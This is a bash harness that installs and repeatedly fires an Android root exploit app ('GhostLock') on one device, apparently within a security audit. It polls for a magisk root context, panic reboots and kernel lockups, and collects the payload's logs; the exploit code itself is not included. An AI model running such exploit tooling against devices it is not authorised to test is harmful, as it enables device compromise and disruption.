#!/usr/bin/env bash
# One clean shot over the APP route (untrusted_app, no Shizuku in the loop).
# usage: hot-app.sh [runner_env] [tag]
export MSYS_NO_PATHCONV=1
SER="-s C101X36101815"
PKG=io.github.ghostlock.dace
OVR="$1"; TAG="${2:-app}"
W="E:/Users/Documents/Agent Workspace/security-audit/work"
LOG=/data/local/tmp/.ghostlock_native.log

say() { echo "[$(date +%H:%M:%S)] $*"; }

say "== install (push + pm install; plain `adb install` is unreliable here) =="
adb $SER push "$W/GhostLockApp/app/build/outputs/apk/debug/app-debug.apk" /data/local/tmp/gl.apk 2>&1 | tail -1
adb $SER shell "pm install -r -d /data/local/tmp/gl.apk" 2>&1 | tr -d '\r' | tail -1
# The install must be verified, not assumed: u34 ran a shot on an APK that
# never installed.  Both sides are hashed, so a silent failure cannot pass.
_L=$(md5sum "$W/GhostLockApp/app/build/outputs/apk/debug/app-debug.apk" | cut -d' ' -f1)
_R=$(adb $SER shell "md5sum \$(pm path $PKG|sed 's/package://')" 2>/dev/null | tr -d '\r' | cut -d' ' -f1)
say "md5 local=$_L remote=$_R"
[ "$_L" = "$_R" ] || { say "FATAL: APK on device is not the one we built"; exit 5; }

say "== clean boot =="
OLD=$(adb $SER shell cat /proc/sys/kernel/random/boot_id | tr -d '\r')
say "old boot=$OLD"
adb $SER reboot >/dev/null 2>&1
n=0
while [ $n -lt 60 ]; do
  sleep 5; n=$((n+1))
  B=$(adb $SER shell cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d '\r')
  C=$(adb $SER shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
  [ -n "$B" ] && [ "$B" != "$OLD" ] && [ "$C" = "1" ] && { say "booted $B (${n}0s)"; break; }
done
[ "$B" = "$OLD" ] && { say "FATAL: never rebooted"; exit 1; }

say "== unlock (no PIN) =="
n=0
while [ $n -lt 10 ]; do
  U=$(adb $SER shell "dumpsys user 2>/dev/null | grep -m1 'Unlock time'" | tr -d '\r')
  case "$U" in *[0-9]*) say "AFU: $U"; break;; esac
  adb $SER shell 'input keyevent 224' >/dev/null 2>&1; sleep 1
  adb $SER shell 'input swipe 233 400 233 120 300' >/dev/null 2>&1; sleep 2
  n=$((n+1))
done
echo "enforce=$(adb $SER shell cat /sys/fs/selinux/enforce 2>/dev/null | tr -d '\r')"

say "== uptime gate (no sampling: settle used to poll /proc/meminfo every 5 s
   and three shots died INSIDE that window) =="
UPT=150
while :; do
  U=$(adb $SER shell "cut -d' ' -f1 /proc/uptime 2>/dev/null" | tr -d '\r')
  case "$U" in
    ''|*[!0-9.]*) sleep 5; continue;;
  esac
  NOW=${U%%.*}
  [ "$NOW" -ge "$UPT" ] && break
  say "  uptime ${NOW}s < ${UPT}s -- sleeping $((UPT-NOW))s"
  sleep $((UPT-NOW))
done
say "  uptime gate passed"
say "== fire (APP route, ovr=[$OVR]) =="
adb $SER shell "am force-stop $PKG" >/dev/null 2>&1
adb $SER shell "rm -f $LOG" >/dev/null 2>&1
BOOT=$(adb $SER shell cat /proc/sys/kernel/random/boot_id | tr -d '\r')
if [ -n "$OVR" ]; then
  adb $SER shell "am start -n $PKG/.RunActivity --ez autorun true --es route app --es runner_env '$OVR'" >/dev/null 2>&1
else
  adb $SER shell "am start -n $PKG/.RunActivity --ez autorun true --es route app" >/dev/null 2>&1
fi

RES=timeout
n=0
UNRESP=0
: > "$W/rn-$TAG-app.log"
while [ $n -lt 80 ]; do
  sleep 5; n=$((n+1))
  # A panic reboots the box and takes the logcat buffer with it, so snapshot
  # the app-side log EVERY iteration instead of only at the end.
  timeout 25 adb $SER shell 'logcat -d -s GhostLock 2>/dev/null' | tr -d '\r' >> "$W/rn-$TAG-app.log"
  ID=$(timeout 25 adb $SER shell 'su -c id 2>/dev/null' | tr -d '\r')
  if echo "$ID" | grep -q "u:r:magisk"; then RES=MAGISK; break; fi
  B2=$(timeout 25 adb $SER shell cat /proc/sys/kernel/random/boot_id 2>/dev/null | tr -d '\r')
  if [ -n "$B2" ] && [ "$B2" != "$BOOT" ]; then RES=PANIC_REBOOT; break; fi
  # ---- HARD STOP: the box is wedged -------------------------------------
  # 2026-10-21 16:16: a shot drove CPU0 to 100% IN KERNEL (soft lockup
  # 1866s, workqueue lockup, rcu stall) and the device was unusable for
  # 31 minutes.  The payload process was the culprit, not the kernel.
  # Every adb call now has a timeout, and a run of unanswered probes means
  # the box is gone -- reboot it instead of waiting it out.
  if [ -z "$B2" ]; then
    UNRESP=$((UNRESP+1))
    say "  device not answering (${UNRESP}/3) -- payload may have wedged the CPU"
    if [ "$UNRESP" -ge 3 ]; then
      RES=WEDGED
      say "== rebooting the wedged device =="
      timeout 30 adb $SER reboot >/dev/null 2>&1
      for w in $(seq 1 40); do
        sleep 10
        S=$(timeout 12 adb get-state 2>/dev/null | tr -d '\r')
        [ "$S" = "device" ] && { say "  device back after $((w*10))s"; break; }
      done
      break
    fi
  else
    UNRESP=0
  fi
  T=$(timeout 25 adb $SER shell "grep -acE 'exploit complete|Write [12] failed|NO root channel reachable|finished rc=' $LOG 2>/dev/null" | tr -d '\r')
  if [ "${T:-0}" != "0" ]; then RES=TERMINAL; break; fi
done
say "RESULT=$RES after $((n*5))s id=[$ID]"
echo "enforce=$(timeout 25 adb $SER shell cat /sys/fs/selinux/enforce 2>/dev/null|tr -d '\r') magiskd=$(timeout 25 adb $SER shell 'ps -A 2>/dev/null|grep -c magiskd'|tr -d '\r')"

# The app-domain native log lives in the APP's device-protected dir (the
# payload writes it itself), NOT in /data/local/tmp -- so the shell cannot
# read it directly; run-as can.
timeout 30 adb $SER shell "run-as $PKG cat /data/user_de/0/$PKG/files/jailbreak/payload.log 2>/dev/null" | tr -d '\r' > "$W/rn-$TAG.log"
adb $SER shell "cat $LOG 2>/dev/null" | tr -d '\r' >> "$W/rn-$TAG.log"
timeout 30 adb $SER shell 'logcat -d -s GhostLock 2>/dev/null' | tr -d '\r' >> "$W/rn-$TAG-app.log"
echo "=== native: $(wc -l < "$W/rn-$TAG.log") lines ==="
grep -aE "W1:|W2|W3|route won|write LANDED|Write [12] failed|routed=|doors open|beacon|uid probe|route=|domain|seccomp" "$W/rn-$TAG.log" | tail -30
echo "=== tail ==="
tail -6 "$W/rn-$TAG.log"
